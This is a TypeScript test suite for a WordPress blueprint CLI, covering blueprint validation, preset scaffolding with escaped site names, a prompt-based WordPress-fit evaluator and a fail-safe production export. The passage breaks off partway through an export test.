import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, it } from 'node:test';
import { fileURLToPath, pathToFileURL } from 'node:url';
import {
  deriveFallbackVerifySpec,
  evaluateFit,
  exportForProduction,
  exportProjectForProduction,
  findVerifyProbePhpPath,
  handleMcpRequest,
  initProject,
  installSkill,
  loadPreset,
  loadRegistry,
  PRESET_NAMES,
  publishStagedBundle,
  sanitizeWpCliCommand,
  scanSecretTokens,
  validateBlueprintFile,
  validateBlueprintObject,
  validateRegistry,
} from '../src/index.js';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const cliEntry = path.resolve(__dirname, '../../dist/cli.js');

function runCli(
  args: string[],
  options: { cwd?: string } = {}
): { code: number; stdout: string; stderr: string } {
  const res = spawnSync(process.execPath, [cliEntry, ...args], {
    cwd: options.cwd,
    encoding: 'utf8',
    stdio: ['ignore', 'pipe', 'pipe'],
  });
  return {
    code: res.status ?? 1,
    stdout: res.stdout ?? '',
    stderr: res.stderr ?? '',
  };
}

describe('first-run CLI', () => {
  it('prints npx commands after init without requiring a global executable', () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-first-run-'));
    try {
      const res = runCli(['init', 'small-business', '--dir', dir]);
      assert.equal(res.code, 0, res.stderr);
      for (const command of ['validate', 'verify', 'boot']) {
        assert.match(res.stdout, new RegExp(`npx wpai-cli@\\d+\\.\\d+\\.\\d+ ${command} `));
      }
      assert.doesNotMatch(res.stdout, /^  wpai /m);
    } finally { fs.rmSync(dir, { recursive: true, force: true }); }
  });
  it('exits with an upgrade instruction before loading the CLI on unsupported Node', () => {
    const script = "Object.defineProperty(process.versions, 'node', { value: '24.17.0' }); await import(process.argv[1]);";
    const res = spawnSync(process.execPath, ['--input-type=module', '-e', script, pathToFileURL(cliEntry).href], { encoding: 'utf8' });
    assert.equal(res.status, 1);
    assert.match(res.stderr, /requires Node.js >=24.18.0/);
    assert.match(res.stderr, /nvm install 24/);
  });
});

describe('wpai validate-registry', () => {
  it('validates registry/wp-capabilities.json against Draft 2020-12 schema', () => {
    const result = validateRegistry();
    assert.equal(result.valid, true, JSON.stringify(result.errors, null, 2));
    assert.equal(result.errors.length, 0);
  });

  it('exits 0 via CLI for valid registry and 1 for invalid registry', () => {
    const okRes = runCli(['validate-registry', '--json']);
    assert.equal(okRes.code, 0, okRes.stderr);
    const parsedOk = JSON.parse(okRes.stdout) as { valid: boolean };
    assert.equal(parsedOk.valid, true);

    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-bad-reg-'));
    try {
      const badPath = path.join(tmpDir, 'bad-registry.json');
      fs.writeFileSync(badPath, JSON.stringify({ registry_version: 'not-semver' }), 'utf8');
      const badRes = runCli(['validate-registry', badPath, '--json']);
      assert.equal(badRes.code, 1);
      const parsedBad = JSON.parse(badRes.stdout) as { valid: boolean; errors: unknown[] };
      assert.equal(parsedBad.valid, false);
      assert.ok(parsedBad.errors.length > 0);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });
});

describe('wpai validate (Blueprint v1 validator)', () => {
  it('accepts a valid Blueprint v1 document', () => {
    const validBp = {
      $schema: 'https://playground.wordpress.net/blueprint-schema.json',
      landingPage: '/',
      preferredVersions: { php: '8.3', wp: 'latest' },
      features: { networking: true, intl: true },
      login: true,
      steps: [
        { step: 'setSiteOptions', options: { blogname: 'Test Site' } },
        {
          step: 'runPHP',
          code: "<?php require_once '/wordpress/wp-load.php'; update_option('blogname', 'Updated');",
        },
        { step: 'wp-cli', command: 'wp option get blogname' },
      ],
    };

    const res = validateBlueprintObject(validBp);
    assert.equal(res.valid, true, JSON.stringify(res.errors, null, 2));
    assert.equal(res.errors.length, 0);
    assert.equal(res.warnings.length, 0);
  });

  it('rejects deprecated pluginZipFile and themeZipFile', () => {
    const res = validateBlueprintObject({
      $schema: 'https://playground.wordpress.net/blueprint-schema.json',
      steps: [
        {
          step: 'installPlugin',
          pluginZipFile: { resource: 'wordpress.org/plugins', slug: 'akismet' },
        },
        {
          step: 'installTheme',
          themeZipFile: { resource: 'wordpress.org/themes', slug: 'twentytwentyfive' },
        },
      ],
    });
    assert.equal(res.valid, false);
    const codes = res.errors.map((e) => e.code);
    assert.ok(codes.includes('DEPRECATED_PLUGIN_ZIP_FILE'));
    assert.ok(codes.includes('DEPRECATED_THEME_ZIP_FILE'));
  });

  it('rejects wrong step name "cli" (must be "wp-cli")', () => {
    const res = validateBlueprintObject({
      $schema: 'https://playground.wordpress.net/blueprint-schema.json',
      steps: [{ step: 'cli', command: 'wp post list' }],
    });
    assert.equal(res.valid, false);
    assert.ok(res.errors.some((e) => e.code === 'INVALID_CLI_STEP_NAME'));
  });

  it('rejects unknown top-level keys', () => {
    const res = validateBlueprintObject({
      $schema: 'https://playground.wordpress.net/blueprint-schema.json',
      siteTitle: 'Not Allowed Top Level',
      steps: [],
    });
    assert.equal(res.valid, false);
    assert.ok(res.errors.some((e) => e.code === 'UNKNOWN_TOP_LEVEL_KEY'));
  });

  it('rejects patch-level PHP version in preferredVersions.php', () => {
    const res = validateBlueprintObject({
      $schema: 'https://playground.wordpress.net/blueprint-schema.json',
      preferredVersions: { php: '8.3.6', wp: 'latest' },
      steps: [],
    });
    assert.equal(res.valid, false);
    assert.ok(res.errors.some((e) => e.code === 'INVALID_PHP_VERSION'));
  });

  it('rejects disallowed features keys', () => {
    const res = validateBlueprintObject({
      $schema: 'https://playground.wordpress.net/blueprint-schema.json',
      features: { networking: true, redis: true },
      steps: [],
    });
    assert.equal(res.valid, false);
    assert.ok(res.errors.some((e) => e.code === 'UNKNOWN_FEATURE_KEY'));
  });

  it('rejects meta object missing required author or title', () => {
    const res = validateBlueprintObject({
      $schema: 'https://playground.wordpress.net/blueprint-schema.json',
      meta: { title: 'Only Title' },
      steps: [],
    });
    assert.equal(res.valid, false);
    assert.ok(res.errors.some((e) => e.code === 'MISSING_META_AUTHOR'));
  });

  it('warns when runPHP calls WordPress functions without wp-load.php', () => {
    const res = validateBlueprintObject({
      $schema: 'https://playground.wordpress.net/blueprint-schema.json',
      steps: [
        {
          step: 'runPHP',
          code: "<?php wp_insert_post(array('post_title' => 'Hello'));",
        },
      ],
    });
    assert.equal(res.valid, true);
    assert.ok(res.warnings.some((w) => w.code === 'RUN_PHP_MISSING_WP_LOAD'));
  });

  it('returns exit 1 via CLI on invalid JSON file', () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-val-'));
    try {
      const badJson = path.join(tmpDir, 'blueprint.json');
      fs.writeFileSync(badJson, '{ invalid json', 'utf8');
      const res = runCli(['validate', badJson, '--json']);
      assert.equal(res.code, 1);
      const parsed = JSON.parse(res.stdout) as { valid: boolean; errors: Array<{ code: string }> };
      assert.equal(parsed.valid, false);
      assert.equal(parsed.errors[0]?.code, 'INVALID_JSON');
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('reports validation errors against the resolved blueprint inside a directory', (t) => {
    const project = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-val-dir-errors-'));
    t.after(() => fs.rmSync(project, { recursive: true, force: true }));
    const blueprint = path.join(project, 'blueprint.json');

    fs.mkdirSync(blueprint);
    const unreadable = validateBlueprintFile(project);
    assert.equal(unreadable.valid, false);
    assert.equal(unreadable.file, blueprint);
    assert.equal(unreadable.errors[0]?.code, 'FILE_READ_ERROR');
    fs.rmdirSync(blueprint);

    fs.writeFileSync(blueprint, '{');
    const malformed = validateBlueprintFile(project);
    assert.equal(malformed.valid, false);
    assert.equal(malformed.file, blueprint);
    assert.equal(malformed.errors[0]?.code, 'INVALID_JSON');

    fs.writeFileSync(blueprint, JSON.stringify({ unexpected: true }));
    const invalid = validateBlueprintFile(project);
    assert.equal(invalid.valid, false);
    assert.equal(invalid.file, blueprint);
    assert.deepEqual(invalid, validateBlueprintFile(blueprint));
  });

  it('resolves <dir>/blueprint.json when given a directory target and returns FILE_READ_ERROR when <dir>/blueprint.json is missing', async () => {
    const siteDir = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-val-dir-ok-'));
    const emptyDir = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-val-dir-empty-'));
    try {
      initProject({ preset: 'small-business', dir: siteDir, name: 'Directory Validate Bakery' });
      const expectedBp = path.join(siteDir, 'blueprint.json');

      // 1. Programmatic validateBlueprintFile(<dir>)
      const directOk = validateBlueprintFile(siteDir);
      assert.equal(directOk.valid, true, JSON.stringify(directOk.errors));
      assert.equal(directOk.file, expectedBp);
      assert.equal(directOk.errors.length, 0);

      // 2. CLI wpai validate <dir> (both --json and human output)
      const cliJsonOk = runCli(['validate', siteDir, '--json']);
      assert.equal(cliJsonOk.code, 0, cliJsonOk.stderr);
      const parsedOk = JSON.parse(cliJsonOk.stdout) as { valid: boolean; file: string; errors: unknown[] };
      assert.equal(parsedOk.valid, true);
      assert.equal(parsedOk.file, expectedBp);

      const cliHumanOk = runCli(['validate', siteDir]);
      assert.equal(cliHumanOk.code, 0, cliHumanOk.stderr);
      assert.match(cliHumanOk.stdout, /VALID:/);
      assert.ok(cliHumanOk.stdout.includes(expectedBp));

      // 3. MCP wpai_validate with directory path
      const mcpOk = (await handleMcpRequest({
        jsonrpc: '2.0',
        id: 101,
        method: 'tools/call',
        params: { name: 'wpai_validate', arguments: { blueprint_path: siteDir } },
      })) as { result: { isError: boolean; content: Array<{ text: string }> } };
      assert.equal(mcpOk.result.isError, false);
      const mcpOkJson = JSON.parse(mcpOk.result.content[0]!.text) as { valid: boolean; file: string };
      assert.equal(mcpOkJson.valid, true);
      assert.equal(mcpOkJson.file, expectedBp);

      // 4. Directory WITHOUT blueprint.json -> clean FILE_READ_ERROR (not uncaught EISDIR)
      const expectedMissingBp = path.join(emptyDir, 'blueprint.json');
      const directMissing = validateBlueprintFile(emptyDir);
      assert.equal(directMissing.valid, false);
      assert.equal(directMissing.file, expectedMissingBp);
      assert.equal(directMissing.errors[0]?.code, 'FILE_READ_ERROR');
      assert.match(directMissing.errors[0]?.message ?? '', /No blueprint\.json found in directory/);

      const cliJsonMissing = runCli(['validate', emptyDir, '--json']);
      assert.equal(cliJsonMissing.code, 1);
      const parsedMissing = JSON.parse(cliJsonMissing.stdout) as {
        valid: boolean;
        file: string;
        errors: Array<{ code: string; message: string }>;
      };
      assert.equal(parsedMissing.valid, false);
      assert.equal(parsedMissing.file, expectedMissingBp);
      assert.equal(parsedMissing.errors[0]?.code, 'FILE_READ_ERROR');

      const cliHumanMissing = runCli(['validate', emptyDir]);
      assert.equal(cliHumanMissing.code, 1);
      assert.match(cliHumanMissing.stderr, /INVALID:/);
      assert.match(cliHumanMissing.stderr, /\(FILE_READ_ERROR\)/);

      // 5. Completely non-existent path still returns FILE_NOT_FOUND
      const notFound = validateBlueprintFile(path.join(emptyDir, 'does-not-exist'));
      assert.equal(notFound.valid, false);
      assert.equal(notFound.errors[0]?.code, 'FILE_NOT_FOUND');
    } finally {
      fs.rmSync(siteDir, { recursive: true, force: true });
      fs.rmSync(emptyDir, { recursive: true, force: true });
    }
  });
});

describe('wpai init (all 6 presets)', () => {
  it('loads every preset directly from canonical blueprints/<preset>/ with zero drift', () => {
    const repoRoot = path.resolve(__dirname, '../../../..');
    for (const preset of PRESET_NAMES) {
      const tpl = loadPreset(preset);
      const canonicalBp = JSON.parse(
        fs.readFileSync(path.join(repoRoot, 'blueprints', preset, 'blueprint.json'), 'utf8')
      );
      const canonicalVerify = JSON.parse(
        fs.readFileSync(path.join(repoRoot, 'blueprints', preset, 'verify.json'), 'utf8')
      );
      assert.deepEqual(tpl.blueprint, canonicalBp, `${preset} blueprint must match canonical file`);
      assert.deepEqual(tpl.verify, canonicalVerify, `${preset} verify.json must match canonical file`);
    }
  });

  for (const preset of PRESET_NAMES) {
    it(`scaffolds "${preset}" into a fresh temp directory with valid blueprint & custom options`, () => {
      const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), `wpai-init-${preset}-`));
      try {
        const customName = `Custom ${preset} Site`;
        const res = initProject({
          preset,
          dir: tmpDir,
          name: customName,
          wp: 'latest',
          php: '8.3',
        });

        assert.equal(res.preset, preset);
        assert.equal(res.name, customName);

        for (const requiredFile of ['blueprint.json', 'verify.json', 'package.json', 'README.md', 'content.wxr']) {
          assert.ok(
            fs.existsSync(path.join(tmpDir, requiredFile)),
            `Expected ${requiredFile} to exist for preset ${preset}`
          );
        }
        assert.ok(
          fs.existsSync(path.join(tmpDir, 'wp-content', 'mu-plugins')),
          `Expected wp-content/mu-plugins for preset ${preset}`
        );
        assert.ok(
          fs.existsSync(path.join(tmpDir, 'wp-content', 'themes')),
          `Expected wp-content/themes for preset ${preset}`
        );

        const bpPath = path.join(tmpDir, 'blueprint.json');
        const val = validateBlueprintFile(bpPath);
        assert.equal(val.valid, true, JSON.stringify(val.errors, null, 2));
        assert.equal(val.warnings.length, 0, JSON.stringify(val.warnings, null, 2));

        const bpJson = JSON.parse(fs.readFileSync(bpPath, 'utf8')) as {
          preferredVersions: { php: string; wp: string };
          steps: Array<{ step: string; options?: Record<string, unknown> }>;
        };
        assert.equal(bpJson.preferredVersions.php, '8.3');
        assert.equal(bpJson.preferredVersions.wp, 'latest');

        const setOpts = bpJson.steps.find((s) => s.step === 'setSiteOptions');
        assert.equal(setOpts?.options?.blogname, customName);

        const verifyJson = JSON.parse(
          fs.readFileSync(path.join(tmpDir, 'verify.json'), 'utf8')
        ) as { expected_blogname?: string };
        assert.equal(verifyJson.expected_blogname, customName);

        const defaultName = loadPreset(preset).defaultName;
        const wxr = fs.readFileSync(path.join(tmpDir, 'content.wxr'), 'utf8');
        assert.ok(
          !wxr.includes(defaultName),
          `${preset} content.wxr must not keep the default site name "${defaultName}" when --name is given`
        );
        assert.ok(wxr.includes(`<title>${customName}</title>`), `${preset} content.wxr channel title must use --name`);

        const pkgJson = JSON.parse(
          fs.readFileSync(path.join(tmpDir, 'package.json'), 'utf8')
        ) as { scripts: Record<string, string> };
        assert.ok(pkgJson.scripts.start?.includes('@wp-playground/cli'));
        assert.ok(pkgJson.scripts.start?.includes('--mount=./wp-content/'), 'start script must mount local wp-content');
        assert.match(pkgJson.scripts.verify ?? '', /^npx --yes wpai-cli@\d+\.\d+\.\d+ verify \.$/);
        assert.match(pkgJson.scripts.validate ?? '', /^npx --yes wpai-cli@\d+\.\d+\.\d+ validate \.$/);

        const readme = fs.readFileSync(path.join(tmpDir, 'README.md'), 'utf8');
        assert.match(readme, /npm start/);
        assert.match(readme, /npx wpai-cli@\d+\.\d+\.\d+ verify \./);
        assert.doesNotMatch(readme, new RegExp(`blueprints/${preset}/`));
      } finally {
        fs.rmSync(tmpDir, { recursive: true, force: true });
      }
    });
  }

  it('derives fallback expected_blogname strictly from configured blogname, never meta.title or preset name', () => {
    assert.deepEqual(
      deriveFallbackVerifySpec({ meta: { title: 'Gallery Title Only' }, steps: [] }),
      {}
    );
    assert.deepEqual(
      deriveFallbackVerifySpec({ siteOptions: { blogname: 'Top Level Name' } }),
      { expected_blogname: 'Top Level Name' }
    );
    assert.deepEqual(
      deriveFallbackVerifySpec({
        meta: { title: 'Gallery Title' },
        steps: [{ step: 'setSiteOptions', options: { blogname: 'Step Name' } }],
      }),
      { expected_blogname: 'Step Name' }
    );
  });

  it('preserves an existing destination README.md when scaffolding', () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-keep-readme-'));
    try {
      const existing = '# My Existing Project\n\nCustom notes that must not be overwritten.\n';
      fs.writeFileSync(path.join(tmpDir, 'README.md'), existing, 'utf8');
      const res = initProject({ preset: 'small-business', dir: tmpDir, name: 'Corner Bakery' });
      assert.equal(fs.readFileSync(path.join(tmpDir, 'README.md'), 'utf8'), existing);
      assert.ok(!res.files_written.includes('README.md'));
      assert.equal(res.source, 'built-in');
      assert.equal(res.asset_source, 'bundled-assets');
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('puts --name into small-business page copy (markup-escaped) and leaves content untouched without --name', () => {
    const named = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-name-content-'));
    const unnamed = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-name-default-'));
    try {
      initProject({ preset: 'small-business', dir: named, name: `Ben & Jerry's <Bakery>` });
      const wxr = fs.readFileSync(path.join(named, 'content.wxr'), 'utf8');
      assert.ok(wxr.includes('<p>Welcome to Ben &amp; Jerry&#039;s &lt;Bakery&gt;. Everything on our counter'));
      assert.ok(wxr.includes('About Ben &amp; Jerry&#039;s &lt;Bakery&gt;</h1>'));
      assert.ok(!wxr.includes('Hearthstone Bakery'));
      assert.ok(!wxr.includes(`Ben & Jerry's`), 'raw markup characters must not be written into WXR');

      initProject({ preset: 'small-business', dir: unnamed });
      assert.equal(
        fs.readFileSync(path.join(unnamed, 'content.wxr'), 'utf8'),
        fs.readFileSync(path.join(loadPreset('small-business').dir, 'content.wxr'), 'utf8')
      );
    } finally {
      fs.rmSync(named, { recursive: true, force: true });
      fs.rmSync(unnamed, { recursive: true, force: true });
    }
  });

  it('preserves supplementary Unicode and escapes the WXR CDATA terminator in preset names', (t) => {
    const project = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-name-unicode-'));
    t.after(() => fs.rmSync(project, { recursive: true, force: true }));
    const name = '🥐 Bakery ]]>';

    initProject({ preset: 'small-business', dir: project, name });
    const wxr = fs.readFileSync(path.join(project, 'content.wxr'), 'utf8');
    assert.ok(wxr.includes('<title>🥐 Bakery ]]&gt;</title>'));
    assert.ok(wxr.includes('<p>Welcome to 🥐 Bakery ]]&gt;.'));
    assert.ok(!wxr.includes(name));

    const blueprint = JSON.parse(fs.readFileSync(path.join(project, 'blueprint.json'), 'utf8'));
    assert.equal(blueprint.steps.find((step: { step: string }) => step.step === 'setSiteOptions').options.blogname, name);
  });

  it('rejects lone surrogates and XML noncharacters before creating a project', (t) => {
    const parent = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-name-invalid-unicode-'));
    t.after(() => fs.rmSync(parent, { recursive: true, force: true }));
    const project = path.join(parent, 'site');

    for (const [char, code] of [['\uD800', 'D800'], ['\uDFFF', 'DFFF'], ['\uFFFE', 'FFFE'], ['\uFFFF', 'FFFF']]) {
      assert.throws(
        () => initProject({ preset: 'small-business', dir: project, name: 'Bakery ' + char }),
        { message: 'Invalid --name: contains XML-incompatible character U+' + code + '.' }
      );
      assert.equal(fs.existsSync(project), false);
    }
  });

  it('rejects --name containing XML-invalid control characters before writing files', () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-name-xml-invalid-'));
    try {
      assert.throws(
        () => initProject({ preset: 'small-business', dir: tmpDir, name: 'Shop\u0001Bad' }),
        /XML-incompatible character U\+0001/
      );
      assert.equal(fs.existsSync(path.join(tmpDir, 'blueprint.json')), false);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('resolves references/wp-capabilities.json automatically from an installed evaluate-fit.mjs copy', () => {
    const tmpWorkspace = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-skill-ref-'));
    try {
      const repoRoot = path.resolve(__dirname, '..', '..', '..', '..');
      const skillDest = path.join(tmpWorkspace, '.agents', 'skills', 'wp-platform-selection');
      fs.mkdirSync(skillDest, { recursive: true });
      fs.cpSync(path.join(repoRoot, 'skills', 'wp-platform-selection'), skillDest, { recursive: true });
      fs.cpSync(
        path.join(repoRoot, 'registry', 'wp-capabilities.json'),
        path.join(skillDest, 'references', 'wp-capabilities.json')
      );
      const out = execFileSync(
        process.execPath,
        [path.join(skillDest, 'scripts', 'evaluate-fit.mjs'), 'website for my bakery'],
        { cwd: tmpWorkspace, encoding: 'utf8' }
      );
      const parsed = JSON.parse(out);
      assert.equal(parsed.decision, 'recommended');
      assert.equal(parsed.blueprint_preset, 'small-business');
    } finally {
      fs.rmSync(tmpWorkspace, { recursive: true, force: true });
    }
  });

  it('runs the skill evaluator through a symlink and finds the workspace agent registry', (t) => {
    const workspace = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-skill-agent-registry-'));
    t.after(() => fs.rmSync(workspace, { recursive: true, force: true }));
    const repoRoot = path.resolve(__dirname, '..', '..', '..', '..');
    const script = path.join(workspace, 'evaluate-fit.mjs');
    fs.copyFileSync(path.join(repoRoot, 'skills/wp-platform-selection/scripts/evaluate-fit.mjs'), script);
    const link = path.join(workspace, 'fit.mjs');
    fs.symlinkSync(script, link);

    const registry = path.join(workspace, '.agents/registry');
    fs.mkdirSync(registry, { recursive: true });
    fs.copyFileSync(path.join(repoRoot, 'registry/wp-capabilities.json'), path.join(registry, 'wp-capabilities.json'));

    const stdout = execFileSync(process.execPath, [link, 'website for my bakery'], {
      cwd: workspace,
      encoding: 'utf8',
    });
    const result = JSON.parse(stdout);
    assert.equal(result.decision, 'recommended');
    assert.equal(result.blueprint_preset, 'small-business');
  });

  it('writes --name literally into WXR even when it contains $ replacement patterns', () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-name-dollar-'));
    try {
      const name = "Dollar $$ Shop $& $` $'";
      initProject({ preset: 'small-business', dir: tmpDir, name });
      const wxr = fs.readFileSync(path.join(tmpDir, 'content.wxr'), 'utf8');
      assert.ok(wxr.includes(`<title>Dollar $$ Shop $&amp; $\` $&#039;</title>`), 'name must be inserted verbatim (escaped only)');
      assert.ok(wxr.trimEnd().endsWith('</rss>'));
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('applies --name to alternate commerce blueprint.woocommerce.json', () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-name-woo-'));
    try {
      initProject({ preset: 'commerce', dir: tmpDir, name: 'Lakeside Cycles', php: '8.3' });
      const woo = JSON.parse(fs.readFileSync(path.join(tmpDir, 'blueprint.woocommerce.json'), 'utf8')) as {
        preferredVersions?: { php?: string };
        steps: Array<{ step: string; options?: Record<string, unknown> }>;
      };
      assert.equal(woo.steps.find((s) => s.step === 'setSiteOptions')?.options?.blogname, 'Lakeside Cycles');
      assert.equal(woo.preferredVersions?.php, '8.3');
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('works from an arbitrary directory outside the repository via CLI', () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-outside-'));
    try {
      const res = runCli(
        ['init', 'small-business', '--dir', tmpDir, '--name', 'Corner Bakery', '--json'],
        { cwd: os.tmpdir() }
      );
      assert.equal(res.code, 0, res.stderr);
      const parsed = JSON.parse(res.stdout) as {
        ok: boolean;
        preset: string;
        name: string;
        source: string;
        asset_source: string;
      };
      assert.equal(parsed.ok, true);
      assert.equal(parsed.preset, 'small-business');
      assert.equal(parsed.name, 'Corner Bakery');
      assert.equal(parsed.source, 'built-in');
      assert.equal(parsed.asset_source, 'bundled-assets');
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });
});

describe('wpai check-fit & catalog', () => {
  const { registry } = loadRegistry();

  it('recommends WordPress for suitable prompts with matching presets', () => {
    const cases: Array<{ prompt: string; expectedDecision: string; expectedPreset: string }> = [
      { prompt: 'website for my bakery', expectedDecision: 'recommended', expectedPreset: 'small-business' },
      {
        prompt: 'Client runs a yoga studio. Needs class times and a contact form, and she wants to post updates herself.',
        expectedDecision: 'recommended',
        expectedPreset: 'small-business',
      },
      { prompt: 'I want to sell my candles online', expectedDecision: 'recommended', expectedPreset: 'commerce' },
      {
        prompt: 'Client sells bike parts, a couple hundred products. Needs stock levels and shipping by weight.',
        expectedDecision: 'recommended',
        expectedPreset: 'commerce',
      },
      {
        prompt: "I've been writing up my hikes in my notes app for years. I'd like a proper blog on my own domain.",
        expectedDecision: 'recommended',
        expectedPreset: 'publishing',
      },
      {
        prompt: "We want a local news site for our town. There's 4 or 5 of us writing, so it needs categories and author pages.",
        expectedDecision: 'recommended',
        expectedPreset: 'publishing',
      },
      {
        prompt: 'I volunteer at a dog rescue and we only have a Facebook page. We want to show the dogs up for adoption and take donations.',
        expectedDecision: 'recommended',
        expectedPreset: 'nonprofit',
      },
      {
        prompt: "this is our cafe's website, my nephew made it. the menu is from last year and I can't work out how to change it",
        expectedDecision: 'recommended',
        expectedPreset: 'small-business',
      },
      {
        prompt: "our hand-coded client site — the guy who made this site left and staff can't change anything; they need to manage the content themselves",
        expectedDecision: 'recommended',
        expectedPreset: 'migration',
      },
      {
        prompt: 'Make a site where I can sell my pottery course',
        expectedDecision: 'contested',
        expectedPreset: 'course',
      },
    ];

    for (const tc of cases) {
      const fit = evaluateFit(tc.prompt, registry);
      assert.equal(
        fit.decision,
        tc.expectedDecision,
        `Prompt "${tc.prompt}" expected ${tc.expectedDecision}, got ${fit.decision}`
      );
      assert.equal(fit.wordpress_fit, true);
      assert.equal(fit.blueprint_preset, tc.expectedPreset);
      assert.ok(fit.matched_signals.length > 0);
    }
  });

  it('rejects WordPress on hard negative controls (app-3, page-2)', () => {
    const controls = [
      { id: 'app-3', prompt: 'small invoicing SaaS, auth, postgres, stripe billing', expectedDomain: 'web-app-saas' },
      { id: 'page-2', prompt: 'I need a page with links to all my socials', expectedDomain: 'single-static-page' },
    ];

    for (const c of controls) {
      const fit = evaluateFit(c.prompt, registry);
      assert.equal(fit.decision, 'not_recommended', `Control ${c.id} should be not_recommended`);
      assert.equal(fit.wordpress_fit, false);
      assert.equal(fit.domain_id, c.expectedDomain);
      assert.equal(fit.blueprint_preset, null);
      assert.ok((fit.preferred_alternatives?.length ?? 0) > 0);
    }
  });

  it('treats documentation / API portals as contested (docs-1), not hard reject', () => {
    const fit = evaluateFit('docs site for our CLI', registry);
    assert.equal(fit.decision, 'contested');
    assert.equal(fit.wordpress_fit, true);
    assert.equal(fit.domain_id, 'developer-docs');
    assert.equal(fit.blueprint_preset, null);
    assert.ok((fit.alternatives_to_consider?.length ?? 0) > 0);
    assert.ok(
      /markdown|git-to-wordpress|trade-off|tradeoff|editorial/i.test(fit.rationale),
      'Contested docs rationale should mention Markdown / editorial trade-offs'
    );
  });

  it('returns needs_clarification for ambiguous requests', () => {
    const fit = evaluateFit('help me build something cool next week', registry);
    assert.equal(fit.decision, 'needs_clarification');
    assert.equal(fit.wordpress_fit, null);
  });

  it('outputs valid JSON from wpai catalog --json and wpai check-fit --json', () => {
    const cat = runCli(['catalog', '--json']);
    assert.equal(cat.code, 0, cat.stderr);
    const parsedCat = JSON.parse(cat.stdout) as { registry_version: string };
    assert.ok(parsedCat.registry_version);

    const fit = runCli(['check-fit', 'docs site for our CLI', '--json']);
    assert.equal(fit.code, 0, fit.stderr);
    const parsedFit = JSON.parse(fit.stdout) as { decision: string; wordpress_fit: boolean; domain_id: string };
    assert.equal(parsedFit.decision, 'contested');
    assert.equal(parsedFit.wordpress_fit, true);
    assert.equal(parsedFit.domain_id, 'developer-docs');
  });
});

describe('wpai export (production handoff bridge)', () => {
  function tmp(prefix: string): string {
    return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  }

  function writeBlueprint(dir: string, bp: Record<string, unknown>): void {
    fs.writeFileSync(
      path.join(dir, 'blueprint.json'),
      JSON.stringify({ $schema: 'https://playground.wordpress.net/blueprint-schema.json', ...bp }, null, 2)
    );
  }

  it('fails safe by default on a preset with runPHP: ok false, nothing written, runPHP reported', () => {
    const srcDir = tmp('wpai-exp-src-');
    const outRoot = tmp('wpai-exp-out-');
    const outDir = path.join(outRoot, 'bundle');
    try {
      initProject({ preset: 'nonprofit', dir: srcDir, name: 'Harbor Rescue' });
      const res = exportForProduction({ target: srcDir, outDir });
      assert.equal(res.ok, false);
      assert.equal(res.complete, false);
      assert.deepEqual(res.files_written, []);
      assert.equal(fs.existsSync(outDir), false, 'no bundle directory should be created');
      const runPhp = res.skipped_steps.find((s) => s.step === 'runPHP');
      assert.ok(runPhp, 'runPHP step must be reported');
      assert.equal(runPhp.blocking, true);
      assert.match(runPhp.location, /^steps\[\d+\]$/);
      // Playground-only operations are reported but do not block; wp-content mkdir is exported, not skipped
      assert.ok(res.skipped_steps.some((s) => s.step === 'login' && !s.blocking));
      assert.ok(!res.skipped_steps.some((s) => s.step === 'mkdir'));
    } finally {
      fs.rmSync(srcDir, { recursive: true, force: true });
      fs.rmSync(outRoot, { recursive: true, force: true });
    }
  });

  it('writes an incomplete bundle marked as such with allowPartial', () => {
    const srcDir = tmp('wpai-exp-src-');
    const outDir = tmp('wpai-exp-out-');
    try {
      initProject({ preset: 'nonprofit', dir: srcDir, name: 'Harbor Rescue' });
      const res = exportForProduction({ target: srcDir, outDir, allowPartial: true });
      assert.equal(res.ok, true);
      assert.equal(res.complete, false);
      assert.ok(res.wp_content_files.some((f) => f.endsWith('wpai-nonprofit.php')));
      assert.ok(res.wp_cli_commands.some((c) => c.includes('blogname') && c.includes('Harbor Rescue')));
      assert.ok(fs.existsSync(path.join(outDir, 'blueprint.json')));
      const deployMd = fs.readFileSync(path.join(outDir, 'DEPLOY.md'), 'utf8');
      assert.match(deployMd, /Incomplete export/);
      assert.match(deployMd, /## Manual Steps Required[\s\S]*runPHP/);
      assert.match(deployMd, /## Not Exported \(Playground-Only/);
      const setupSh = fs.readFileSync(path.join(outDir, 'setup.sh'), 'utf8');
      assert.match(setupSh, /INCOMPLETE EXPORT/);
      assert.doesNotMatch(setupSh, /provisioning complete/);
    } finally {
      fs.rmSync(srcDir, { recursive: true, force: true });
      fs.rmSync(outDir, { recursive: true, force: true });
    }
  });

  it('reports a complete export when every operation translates', () => {
    const srcDir = tmp('wpai-exp-src-');
